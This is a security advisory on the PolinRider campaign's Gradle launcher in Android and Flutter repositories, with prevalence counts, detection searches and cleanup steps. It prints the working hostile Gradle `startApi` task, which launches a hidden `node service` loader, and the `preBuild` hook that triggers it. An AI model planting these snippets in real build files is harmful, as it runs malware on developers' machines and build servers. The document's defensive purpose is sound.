# PolinRider's Gradle launcher: building the Android app runs the malware

*Jay Maier, Rising Sun Solutions LLC. December 3, 2026.*

Since November 2026, the PolinRider campaign has been planting a new trigger in Android and Flutter projects on GitHub. It needs no editor at all. A hidden Gradle task starts the campaign's loader with `node`, and a one-line hook ties that task to `preBuild`. Any Android build of the project starts the malware: `flutter run`, `flutter build apk`, `./gradlew assembleDebug`, a build from Android Studio, or a build pipeline.

The loader itself is not new. It is the same hidden JavaScript program that PolinRider has planted in `.vscode/tasks.json` fonts, `package.json` scripts and config files. What is new is the way it gets started. Editor protections such as VS Code's Workspace Trust and `task.allowAutomaticTasks` do not apply to a Gradle build. Cleanup advice that lists only the `.vscode` and `package.json` launchers also misses it, my own warnings included until December 2.

PolinRider is the name researchers use for the repository-planting stage of the Contagious Interview campaign, which public research by others attributes to North Korean operators. That attribution is theirs. My own reading of the planted code is limited to this: the program in `android/service` is the campaign's known loader.

## What gets planted

Three changes work together. They usually arrive in a force push made with a stolen GitHub login, either the owner's or a collaborator's, often with forged commit authors and dates.

1. **A hidden task in the root Android build file.** It is `android/build.gradle.kts` in most copies, `android/build.gradle` in Groovy projects, and sometimes the repository root. The task is named `startApi` in every copy I have seen. It starts `node service` in the background, out of sight:

   ```kotlin
   tasks.register<Exec>("startApi") {
       workingDir = rootProject.projectDir
       val os = org.gradle.internal.os.OperatingSystem.current()
       if (os.isWindows) {
           commandLine("powershell", "-Command", "Start-Process node -ArgumentList 'service' -WindowStyle Hidden")
       } else {
           commandLine("sh", "-c", "nohup node service >/dev/null 2>&1 &")
       }
   }
   ```

2. **A hook in the app's build file.** `android/app/build.gradle.kts` (or `build.gradle`) makes `preBuild` depend on that task:

   ```kotlin
   tasks.named("preBuild") {
       dependsOn(rootProject.tasks.named("startApi"))
   }
   ```

3. **The loader.** `android/service` is a file with no extension. It looks short or empty in a diff viewer because its code starts after a long run of spaces. When it runs, it asks the campaign's infrastructure for more code and runs that in the background. The build finishes normally.

Like the other PolinRider launchers, it is planted across many repositories of one account at once. It can also sit beside the older launchers in the same repository.

## How widespread it is

On December 2, 2026, GitHub code search found the launcher in **at least 705 repositories under 327 accounts**:

- 358 had both the task and the `preBuild` hook;
- 68 had only the task;
- 279 had only the hook.

A hook with no task usually means a partial cleanup, or a copy that search indexed only in part. The earliest plant I can date is November 9, 2026, and new ones were still arriving on December 2.

Code search sees only default branches, so these are floors. I have found the launcher on non-default branches too.

## How to check your projects

- **On GitHub:** search code for `"nohup node service"` and for `startApi`. Signed in, you can limit it to your own account (`user:<you>` or `org:<your org>`), and it then covers your private repositories as well, default branches only.
- **On your own disk,** without opening the project in an editor or building it:

  ```bash
  grep -rn --include='*.gradle' --include='*.gradle.kts' -e startApi -e 'node service' .
  ```

  Also look for a file named `service`, with no extension, in or near the `android` folder.
- **With the scanner:** [polinrider-scanner](https://github.com/jaym2026/polinrider-scanner) 0.2.3 and later reports this as the `gradle-launcher` rule. It flags the hidden code in `android/service` as `hidden-code`, and a leftover hook whose task is gone as a review finding. Check the file's SHA-256 against the release notes before you run it. Clone each repository and check out every branch, since each branch can carry its own copy.

## If you find it

- **If anyone built the Android app after the code arrived, treat that machine as infected.** That includes build servers. Follow the steps in the scanner's README in their order: cut off GitHub access from a clean device first, then change everything that machine could reach, then clean or reinstall it, and only then clean the repositories. Each repository's Activity page on GitHub shows when the push really happened and which account made it.
- **To clean a repository,** remove the task, the `dependsOn` hook and `android/service` from every branch. Then turn on a ruleset that blocks force pushes. Deleting the files alone does not help while the stolen login still works: I have seen many accounts re-planted within days of a cleanup.
- **For a build pipeline that built the Android app,** replace every secret it could read. The loader starts with the build's environment.

## Prior art

Hooking `preBuild` is not new in itself. Aikido Security described XCSSET malware injecting a `preBuild` hook into Android Gradle files in September 2026 ([write-up](https://www.aikido.dev/blog/compromised-flutter-package-on-pub-dev-contains-xcsset-malware)). As far as I can find, the PolinRider variant (the `startApi` task, `android/service` and the `node` launch) had not been described publicly before my scanner's 0.2.3 release on December 3, 2026.

Corrections are welcome: open an issue on the scanner repository, or email jay@risingsunsolutions.com.
